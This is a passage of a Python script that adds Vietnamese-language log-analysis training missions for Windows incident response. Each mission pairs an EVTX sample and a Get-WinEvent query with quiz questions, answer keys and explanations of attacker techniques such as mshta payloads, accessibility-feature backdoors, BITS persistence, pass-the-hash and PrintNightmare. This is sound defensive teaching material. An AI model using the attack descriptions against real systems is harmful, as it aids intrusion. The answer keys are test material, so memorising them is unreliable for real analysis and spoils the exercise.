      q("File có bao nhiêu event?", "số nguyên", [["3"]], "3 event: 2×Sysmon 1, 1×Sysmon 7."),
      q("msxsl.exe được chạy từ đường dẫn nào (điểm rất đáng ngờ)?", "một phần đường dẫn", [["vboxsrv"], ["\\\\"]], "\\\\vboxsrv\\HTools\\msxsl.exe — chạy trực tiếp từ share mạng, không phải từ đĩa local."),
      q("Hai tham số truyền cho msxsl.exe có đuôi gì?", "đuôi file", [["dat"], ["xsl"]], "cả hai đều là test.dat (được dùng như file XSL)."),
      q("DLL nào được msxsl.exe nạp để xử lý XSL?", "tên DLL", [["msxml"]], "C:\\Windows\\System32\\msxml3.dll."),
      q("Process con của msxsl.exe?", "tên process", [["cmd"]], "cmd.exe — script trong XSL đã thực thi lệnh."),
      o("XSL script processing (T1220) hoạt động thế nào?", "tự luận",
        "msxsl.exe là công cụ Microsoft (không cài sẵn) dùng để transform XML bằng XSLT; XSLT của msxml cho phép nhúng JScript/VBScript (msxsl:script). Attacker đưa một file 'trông như dữ liệu' (test.dat) chứa XSL độc và gọi msxsl.exe để nó biên dịch/chạy script đó → thực thi code mà không cần file .exe độc. Kèm wmic /FORMAT: hoặc msxsl thường được dùng để né AppLocker vì msxsl.exe không nằm trong danh sách chặn mặc định. Dấu hiệu trong file: image chạy từ share UNC, tham số là file .dat, load msxml3.dll, sinh cmd.exe.")
    ]
  },
  {
    "title": "mshta + SharpShooter (C2 port 4443)",
    "tactic": "Execution (T1218.005)",
    "file": "Execution/sysmon_mshta_sharpshooter_stageless_meterpreter.evtx",
    "hint": "Xem đường dẫn của file .hta và kết nối mạng sau đó.",
    "command": "Get-WinEvent -Path \"Execution/sysmon_mshta_sharpshooter_stageless_meterpreter.evtx\" -Oldest | Format-List TimeCreated,Id,Image,CommandLine,DestinationIp,DestinationPort",
    "questions": [
      q("File có bao nhiêu event?", "số nguyên", [["3"]], "3 event: 2×Sysmon 1, 1×Sysmon 3."),
      q(".hta được chạy từ thư mục nào?", "một phần đường dẫn", [["temporary internet files"], ["content ie5"]], "…\\Temporary Internet Files\\Content.IE5\\S97WTYG7\\update.hta — payload rơi vào cache của IE."),
      q("Port mà mshta.exe kết nối ra?", "số port", [["4443"]], "4443 — thường là HTTPS listener của Metasploit/meterpreter."),
      q("IP đích của kết nối?", "IP", [["10.0.2.18"]], "10.0.2.18."),
      q("Process nào chạy sau mshta.exe?", "tên process", [["dllhost"]], "dllhost.exe /Processid:{AB8902B4-…} — COM surrogate được dùng để chứa payload .NET (stageless shellcode qua MSHTML/COM)."),
      o("Vì sao mshta vẫn là lựa chọn phổ biến của red team?", "tự luận",
        "mshta.exe là binary Microsoft ký sẵn trong System32 và thực thi HTA (HTML Application) — nghĩa là HTML + VBScript/JScript + ActiveX. Script có thể tải và chạy shellcode trong bộ nhớ, không cần ghi file .exe; allowlisting theo đường dẫn không chặn. SharpShooter/Unicorn tạo HTA stageless (nhúng cả payload) để tránh phải tải stage 2. Detection: sysmon 1 với mshta.exe + URL/đường dẫn ngoài System32, mshta sinh process con (powershell, rundll32, dllhost), và Sysmon 3 tới port lạ như 4443.")
    ]
  },
  {
    "title": "svchost.exe sinh cmd.exe chạy quyền SYSTEM",
    "tactic": "Execution (T1059.003)",
    "file": "Execution/revshell_cmd_svchost_sysmon_1.evtx",
    "hint": "Chỉ 4 event Sysmon 1 — câu chuyện nằm ở quan hệ parent/child và tham số service của svchost.",
    "command": "Get-WinEvent -Path \"Execution/revshell_cmd_svchost_sysmon_1.evtx\" -Oldest | Format-Table TimeCreated,Id,Image,CommandLine,ParentImage,ParentCommandLine,User",
    "questions": [
      q("File có bao nhiêu event?", "số nguyên", [["4"]], "4 event, tất cả là Sysmon 1 (Process Create)."),
      q("User của cmd.exe?", "tên account", [["system"]], "NT AUTHORITY\\SYSTEM."),
      q("ParentImage của cmd.exe là gì?", "tên process", [["svchost"]], "C:\\Windows\\System32\\svchost.exe."),
      q("Tham số svchost cho biết service nào đang chạy?", "tên service", [["gpsvc"]], "-k netsvcs -p -s gpsvc (Group Policy Client)."),
      o("Vì sao 'svchost.exe sinh cmd.exe' là một trong những dấu hiệu bị bỏ qua nhiều nhất?", "tự luận",
        "svchost.exe là host chung cho hàng trăm service nên nó sinh process con liên tục; analyst thường coi là nhiễu. Nhưng svchost chỉ nên chạy các service DLL, KHÔNG nên sinh cmd.exe/powershell.exe. Khi thấy svchost → cmd.exe với User SYSTEM, khả năng cao là (a) reverse shell được cài như service, (b) lợi dụng service có quyền cao để chạy lệnh, hoặc (c) một DLL malicious được nạp vào svchost rồi tạo shell. Cần đối chiếu ParentCommandLine (-s <service>) với danh sách service hợp lệ, và xem 7045/4697 gần đó xem service mới có được cài không.")
    ]
  },
  {
    "title": "Accessibility backdoor: osk.exe từ màn hình logon",
    "tactic": "Persistence (T1546.008)",
    "file": "Persistence/persistence_accessibility_features_osk_sysmon1.evtx",
    "hint": "ParentImage của osk.exe rất quan trọng — nó là process của màn hình đăng nhập.",
    "command": "Get-WinEvent -Path \"Persistence/persistence_accessibility_features_osk_sysmon1.evtx\" -Oldest | Format-Table TimeCreated,Id,EventType,TargetObject,Image,ParentImage,User,CommandLine",
    "questions": [
      q("File có bao nhiêu event?", "số nguyên", [["3"]], "3 event: 1×Sysmon 12, 2×Sysmon 1."),
      q("Process bị lợi dụng (backdoor)?", "tên process", [["osk"]], "osk.exe (On-Screen Keyboard) — một trong các 'accessibility features' chạy được từ màn hình logon."),
      q("ParentImage của osk.exe?", "tên process", [["logonui"], ["utilman"]], "C:\\Windows\\System32\\Utilman.exe / LogonUI.exe — tức nó được gọi từ màn hình đăng nhập."),
      q("Lệnh được thực thi ngay sau khi có shell SYSTEM?", "tên lệnh", [["whoami"]], "whoami — kiểm tra quyền."),
      q("User của whoami.exe?", "tên account", [["system"]], "NT AUTHORITY\\SYSTEM (dù chưa đăng nhập)."),
      o("Vì sao accessibility features (osk/utilman/magnify/narrator) là backdoor logon bền bỉ?", "tự luận",
        "Windows cho phép các 'ease of access' binary chạy TRƯỚC khi đăng nhập, dưới quyền SYSTEM (vì chúng được gọi từ LogonUI/Utilman). Kẻ tấn công thay file osk.exe/utilman.exe bằng cmd.exe hoặc một binary của mình (hoặc dùng IFEO/Image File Execution Options để redirect) → bấm nút trên màn hình logon là có shell SYSTEM, không cần mật khẩu. Đây là kỹ thuật backdoor vật lý kinh điển (T1546.008) vẫn dùng khi có quyền admin máy. Detection: hash/ký của osk.exe, utilman.exe, sethc.exe thay đổi; Sysmon 1 với Image=osk.exe có parent LogonUI/Utilman và sinh cmd.exe/whoami.exe; hoặc Sysmon 12/13 trên IFEO 'Debugger' của các binary này.")
    ]
  },
  {
    "title": "BITS job persistence (SetNotifyCmdLine)",
    "tactic": "Persistence (T1197)",
    "file": "Persistence/sysmon_1_persist_bitsjob_SetNotifyCmdLine.evtx",
    "hint": "Tìm command line '/c notepad.exe' và parent svchost — đó là BITS service gọi lệnh thông báo.",
    "command": "Get-WinEvent -Path \"Persistence/sysmon_1_persist_bitsjob_SetNotifyCmdLine.evtx\" -Oldest | Format-Table TimeCreated,Id,Image,CommandLine,ParentImage,ParentCommandLine,DestinationPort",
    "questions": [
      q("File có bao nhiêu event?", "số nguyên", [["6"]], "6 event: 5×Sysmon 1, 1×Sysmon 3."),
      q("Lệnh được chạy khi BITS job hoàn tất?", "một phần command line", [["notepad"]], "/c notepad.exe."),
      q("ParentImage của cmd.exe đó là gì?", "tên process", [["svchost"]], "C:\\Windows\\System32\\svchost.exe — service BITS (Chủ host) chạy lệnh notify."),
      q("Process nào đại diện cho BITS UI trong file?", "tên process", [["mobsync"]], "mobsync.exe (sync center / BITS UI)."),
      q("Port outbound trong event Sysmon 3?", "số port", [["443"]], "443 tới 151.101.128.133."),
      o("Vì sao BITS là nơi lý tưởng để giữ persistence và tải payload?", "tự luận",
        "BITS (Background Intelligent Transfer Service) là service hệ thống chạy dưới SYSTEM, tự chạy lại sau reboot, và tải file qua HTTP(S) kèm khả năng resume — nên traffic 'giống Windows Update', ít bị chặn. Attacker dùng bitsadmin / PowerShell (Start-BitsTransfer) tạo job, và đặt SetNotifyCmdLine để khi job xong thì SYSTEM chạy một lệnh tuỳ ý → persistence không cần service hay task (T1197). Detection: event BITS-Client 3 (job created), 4 (notify cmdline), 59/60 (transfer), và Sysmon 1 khi parent là svchost chạy cmd/powershell với command line lạ.")
    ]
  },
  {
    "title": "Thêm member vào Administrators (4732)",
    "tactic": "Persistence (T1098)",
    "file": "Persistence/Network_Service_Guest_added_to_admins_4732.evtx",
    "hint": "Đọc TargetUserName (group) và SubjectUserName (người thực hiện); MemberName có thể không phân giải được.",
    "command": "Get-WinEvent -Path \"Persistence/Network_Service_Guest_added_to_admins_4732.evtx\" -Oldest | Format-List TimeCreated,Id,MemberName,MemberSid,TargetUserName,SubjectUserName",
    "questions": [
      q("File có bao nhiêu event?", "số nguyên", [["2"]], "2 event, đều là 4732."),
      q("Event ID nào = thêm member vào security-enabled LOCAL group?", "Event ID", [["4732"]], "4732."),
      q("Group mà member được thêm vào?", "tên group", [["administrators"]], "Administrators."),
      q("Ai đã thực hiện việc thêm member?", "tên account", [["ieuser"]], "IEUser."),
      q("Event 4732 chạy ở channel nào?", "tên channel", [["security"]], "Security."),
      o("Vì sao 4732/4728 quan trọng hơn nhiều event 'ồn ào' khác?", "tự luận",
        "Vì thay đổi group là thay đổi quyền bền vững: attacker thêm account vào Administrators (local, 4732) hoặc Domain Admins (domain, 4728) sẽ giữ được quyền truy cập kể cả khi malware bị xoá. Khối lượng event rất nhỏ (chỉ khi thật sự có thay đổi group) nên gần như không có false positive; cần đối chiếu account thực hiện với change-management. Trong file này MemberName = '-' (không phân giải được tên) → phải dùng MemberSid để biết chính xác ai được thêm, một chi tiết thực tế rất hay gặp.")
    ]
  },
  {
    "title": "Pass-the-hash: LogonType 9 (NewCredentials)",
    "tactic": "Lateral Movement (T1550.002)",
    "file": "Lateral Movement/LM_4624_mimikatz_sekurlsa_pth_source_machine.evtx",
    "hint": "LogonType 9 không phải logon mạng thông thường — nó là dấu vết của runas /netonly và mimikatz sekurlsa::pth.",
    "command": "Get-WinEvent -Path \"Lateral Movement/LM_4624_mimikatz_sekurlsa_pth_source_machine.evtx\" -Oldest | Format-Table TimeCreated,Id,LogonType,SubjectUserName,TargetUserName,ProcessName,IpAddress,NewProcessName",
    "questions": [
      q("File có bao nhiêu event?", "số nguyên", [["6"]], "6 event: 3×4688, 1×4624, 1×4672, 1×1102."),
      q("LogonType của event 4624?", "số", [["9"]], "LogonType 9."),
      q("LogonType 9 có nghĩa là gì?", "mô tả ngắn", [["newcredentials"], ["netonly"], ["runas"], ["explicit"]], "NewCredentials: process mới dùng credential khác cho các kết nối mạng ra ngoài (runas /netonly) — không tạo logon session mới hoàn toàn."),
      q("Account liên quan?", "tên account", [["user01"]], "user01."),
      q("Event 1102 xuất hiện trong file — đó là gì?", "mô tả ngắn", [["log cleared"], ["xoa log"], ["audit log"], ["1102"]], "1102 = Security audit log was cleared — dấu hiệu che dấu vết ngay trong cùng file."),
      o("Vì sao pass-the-hash lại để lại LogonType 9 + 4672 + 4688 'cùng một cụm'?", "tự luận",
        "mimikatz sekurlsa::pth tạo một process (thường cmd.exe) với token chứa NTLM hash của nạn nhân: nó gọi LsaLogonUser với LOGON32_LOGON_NEW_CREDENTIALS (type 9) để process dùng credential đó cho network, và vì hash thuộc account đặc quyền nên ngay sau đó có 4672 (special privileges). 4688 ghi các process con (cmd.exe, conhost.exe) chạy dưới token đó với SubjectUserName = machine account (PC01$). Vì vậy bộ ba 4624 LT9 → 4672 → 4688 với cùng LogonId/thời điểm là chữ ký PtH (T1550.002), và LogonType 9 nói chung rất hiếm trên workstation bình thường.")
    ]
  },
  {
    "title": "Copy file từ xa qua admin share (869×5145)",
    "tactic": "Lateral Movement (T1021.002)",
    "file": "Lateral Movement/LM_5145_Remote_FileCopy.evtx",
    "hint": "File chỉ có 1 loại event nhưng số lượng lớn; xem ShareName, IpAddress và AccessMask.",
    "command": "Get-WinEvent -Path \"Lateral Movement/LM_5145_Remote_FileCopy.evtx\" -Oldest | Select-Object TimeCreated,ShareName,RelativeTargetName,AccessMask,SubjectUserName,IpAddress -First 15",
    "questions": [
      q("File có bao nhiêu event?", "số nguyên", [["869"]], "869 event."),
      q("Tất cả event đều là Event ID nào?", "Event ID", [["5145"]], "5145 (Detailed File Share) — audit chi tiết truy cập qua SMB."),
      q("Account được dùng để truy cập share?", "tên account", [["administrator"]], "Administrator."),
      q("IP nguồn của các kết nối SMB?", "IP", [["10.0.2.15"]], "10.0.2.15."),
      q("AccessMask của event đầu tiên?", "ví dụ 0x100080", [["100080|0x100080"]], "0x100080 (ReadData/ReadAttributes trên share)."),
      o("869 event 5145 trong thời gian ngắn nói lên điều gì?", "tự luận",
        "Đó là một lần copy/duyệt file hàng loạt qua SMB, không phải hành vi người dùng thông thường: mỗi file/thư mục được kiểm tra quyền đều sinh một 5145. Kết hợp Administrator + một IP nguồn duy nhất + hàng trăm lượt truy cập liên tiếp vào admin share (C$/ADMIN$) là dấu hiệu copy dữ liệu (staging/exfil) hoặc rải tool sang máy khác (psexec/impacket copy service binary). Điều tra tiếp: đối chiếu 5140 (share access), 4688 trên máy đích, và kích thước/thời gian file để phân biệt copy tool và exfil.")
    ]
  },
  {
    "title": "WinRM exec — winrshost → cmd /C ipconfig",
    "tactic": "Lateral Movement (T1021.006)",
    "file": "Lateral Movement/LM_winrm_exec_sysmon_1_winrshost.evtx",
    "hint": "winrshost.exe xuất hiện là dấu hiệu lệnh được chạy qua WinRM/PowerShell Remoting.",
    "command": "Get-WinEvent -Path \"Lateral Movement/LM_winrm_exec_sysmon_1_winrshost.evtx\" -Oldest | Format-List TimeCreated,Id,Image,CommandLine,ParentImage,User",
    "questions": [
      q("File có bao nhiêu event?", "số nguyên", [["3"]], "3 event, tất cả Sysmon 1."),
      q("Process đặc trưng của WinRM remoting?", "tên process", [["winrshost"]], "winrshost.exe (C:\\Windows\\System32\\WinrsHost.exe -Embedding)."),
      q("Lệnh được chạy qua WinRM?", "một phần command line", [["ipconfig"]], "C:\\Windows\\system32\\cmd.exe /C ipconfig."),
      q("Account thực hiện?", "tên account", [["administrator"], ["insecurebank"]], "insecurebank\\Administrator."),
      q("Domain của account?", "tên domain", [["insecurebank"]], "INSECUREBANK."),
      o("Vì sao WinRM exec khó bị chặn hơn psexec?", "tự luận",
        "WinRM/PowerShell Remoting dùng chính giao thức WS-Management trên 5985/5986 — cùng port với các công cụ quản trị hợp pháp (Ansible, SCCM, admin scripts), nên chặn theo port là không thực tế; lệnh chạy trong wsmprovhost/winrshost dưới user đăng nhập, không cần copy binary sang máy đích như psexec (tránh được 7045 và 5145 svcctl). Detection: Sysmon 1 với Image=winrshost.exe/wsmprovhost.exe, WinRM-Operational 91/168, PowerShell 4104 trên máy đích, và 4624 LogonType 3 từ IP nguồn tới 5985.")
    ]
  },
  {
    "title": "SpoolSample — mở named pipe spoolss",
    "tactic": "Lateral Movement (T1021.002 / T1068)",
    "file": "Lateral Movement/spoolsample_5145.evtx",
    "hint": "Một event duy nhất: nhìn RelativeTargetName và ShareName.",
    "command": "Get-WinEvent -Path \"Lateral Movement/spoolsample_5145.evtx\" -Oldest | Format-List TimeCreated,SubjectUserName,IpAddress,ShareName,RelativeTargetName,AccessMask",
    "questions": [
      q("File có bao nhiêu event?", "số nguyên", [["1"]], "1 event duy nhất (5145)."),
      q("Named pipe được mở trong event?", "tên pipe", [["spoolss"]], "spoolss — named pipe của Print Spooler."),
      q("Share chứa named pipe đó?", "một phần tên share", [["ipc"]], "\\\\*\\IPC$ (IPC$ là nơi các named pipe được publish)."),
      q("IP nguồn kết nối?", "IP", [["10.0.2.17"]], "10.0.2.17."),
      q("Account thực hiện?", "tên account", [["ieuser"]], "IEUser."),
      o("SpoolSample / PrintNightmare liên quan gì đến named pipe spoolss?", "tự luận",
        "Print Spooler publish named pipe spoolss qua SMB (IPC$). Công cụ SpoolSample ép máy bị chiếm kết nối tới một UNC attacker kiểm soát, khiến dịch vụ spooler của máy đó xác thực ra ngoài → thu được NetNTLM của machine account (dùng cho relay/PrinterBug). PrintNightmare (CVE-2021-1675/34527) đi xa hơn: gọi RpcAddPrinterDriverEx qua chính pipe spoolss để nạp DLL độc với quyền SYSTEM → RCE. Vì vậy 5145 với RelativeTargetName = spoolss từ một máy/host lạ là chỉ dấu tấn công spooler; cần xem thêm 4624 LT3 tới máy nguồn, và log PrintService/Operational.")
    ]
  },
  {
    "title": "BloodHound/SharpHound — enumerate qua samr",
    "tactic": "Discovery (T1087.002 / T1069)",
    "file": "Discovery/discovery_bloodhound.evtx",
    "hint": "9 event 5145 vào IPC$ với các named pipe khác nhau: samr, lsarpc, srvsvc… là chữ ký enumeration tự động.",
    "command": "Get-WinEvent -Path \"Discovery/discovery_bloodhound.evtx\" -Oldest | Format-Table TimeCreated,SubjectUserName,IpAddress,ShareName,RelativeTargetName",
    "questions": [
      q("File có bao nhiêu event?", "số nguyên", [["10"]], "10 event: 9×5145, 1×1102."),
      q("Có bao nhiêu event 5145?", "số nguyên", [["9"]], "9 event 5145."),
      q("Named pipe dùng để query account/group trong AD?", "tên pipe", [["samr"]], "samr (SAM Remote Protocol) — pipe đầu tiên BloodHound/SharpHound dùng để liệt kê user, group, domain trust."),
      q("Account thực hiện enumeration?", "tên account", [["admin01"]], "admin01."),
      q("IP nguồn?", "IP", [["10.0.2.18"]], "10.0.2.18."),
      o("Vì sao chuỗi 5145 vào IPC$ với nhiều named pipe khác nhau là dấu hiệu recon tự động?", "tự luận",
        "Một người dùng thật chỉ chạm 1–2 pipe khi mở explorer/kết nối share; công cụ recon (SharpHound, PowerView, BloodHound, impacket) lần lượt mở samr → lsarpc → srvsvc → netlogon trên IPC$ của nhiều host để lấy toàn bộ quan hệ ACL/group. Chữ ký: cùng một account, cùng IP, nhiều pipe và nhiều host trong thời gian ngắn; thường kèm 4798/4799, 4661/4662 nếu bật DS auditing. Trong file còn một 5145 vào SYSVOL từ machine account (WIN-77…$) — cũng là hành vi điều tra domain. Đây là bước 'Discovery' trước khi chọn đường leo thang.")
    ]
  },
  {
    "title": "4798/4799 — liệt kê user và group",
    "tactic": "Discovery (T1069.001 / T1087.001)",
    "file": "Discovery/discovery_local_user_or_group_windows_security_4799_4798.evtx",
    "hint": "4798 = liệt kê group của một user, 4799 = liệt kê member của một group. Hai chiều khác nhau.",
    "command": "Get-WinEvent -Path \"Discovery/discovery_local_user_or_group_windows_security_4799_4798.evtx\" -Oldest | Format-List TimeCreated,Id,SubjectUserName,TargetUserName",
    "questions": [
      q("File có bao nhiêu event?", "số nguyên", [["3"]], "3 event: 2×4798, 1×4799."),
      q("4799 nghĩa là gì?", "mô tả ngắn", [["enumerat"], ["liet ke"], ["group membership"]], "4799 = A security-enabled local group membership was enumerated (liệt kê member của một group)."),
      q("Có bao nhiêu event 4798?", "số nguyên", [["2"]], "2 event 4798 (liệt kê group của một user)."),
      q("Ai là người thực hiện enumeration?", "tên account", [["ieuser"]], "IEUser."),
      q("Group nào bị liệt kê trong 4799?", "tên group", [["administrators"]], "Administrators."),
      o("Khi nào 4798/4799 xuất hiện và vì sao chúng có ích cho defender?", "tự luận",
        "Hai event này chỉ được ghi khi bật 'Audit User Account Management'/'Audit Security Group Management' (và tương ứng trên domain), mỗi lần có API liệt kê (NetUserGetLocalGroups / NetLocalGroupGetMembers). Chúng ít xuất hiện trong hoạt động bình thường nên là tín hiệu recon rẻ và rõ: một account lạ liệt kê Administrators/Remote Desktop Users ngay sau khi đăng nhập là dấu hiệu leo thang sắp xảy ra. Điều tra: đối chiếu với 4688 (net.exe, net1.exe, whoami /groups, PowerShell) cùng thời điểm để biết công cụ đã dùng.")
    ]
  }
]

with open(PATH, encoding="utf-8") as f:
    doc = json.load(f)

have = {m["title"] for m in doc["missions"]}
added = 0
for m in NEW:
    if m["title"] in have:
        continue
    doc["missions"].append(m)
    added += 1

with open(PATH, "w", encoding="utf-8") as f:
    json.dump(doc, f, ensure_ascii=False, indent=2)

total_q = sum(len(m["questions"]) for m in doc["missions"])
print(f"added {added} missions -> {len(doc['missions'])} missions, {total_q} questions")
